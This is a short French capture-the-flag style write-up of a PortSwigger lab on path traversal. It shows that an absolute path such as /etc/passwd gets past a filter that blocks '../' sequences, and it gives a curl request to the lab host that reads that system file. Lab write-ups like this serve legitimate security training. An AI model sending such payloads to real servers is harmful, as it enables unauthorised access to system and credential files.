---
icon: folder-tree
---

# Path traversal avec contournement absolu lorsque les séquences sont bloquées

### File path traversal, traversal sequences blocked with absolute path bypass

{% embed url="https://portswigger.net/web-security/file-path-traversal/lab-absolute-path-bypass" %}

L’application bloque les séquences de traversée (`../`), mais traite le nom de fichier fourni comme étant relatif à un répertoire de travail par défaut.

Pour résoudre le lab, il suffit de récupérer le contenu du fichier **/etc/passwd**.

Comme les séquences de traversée sont filtrées, on peut contourner le mécanisme en indiquant directement un chemin absolu :

```bash
/etc/passwd
```

Exemple avec **curl** :

{% code overflow="wrap" %}
```bash
curl 'https://0ac400440477a34780513f2a000f00a1.web-security-academy.net/image?filename=/etc/passwd'
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (251).png" alt=""><figcaption></figcaption></figure>
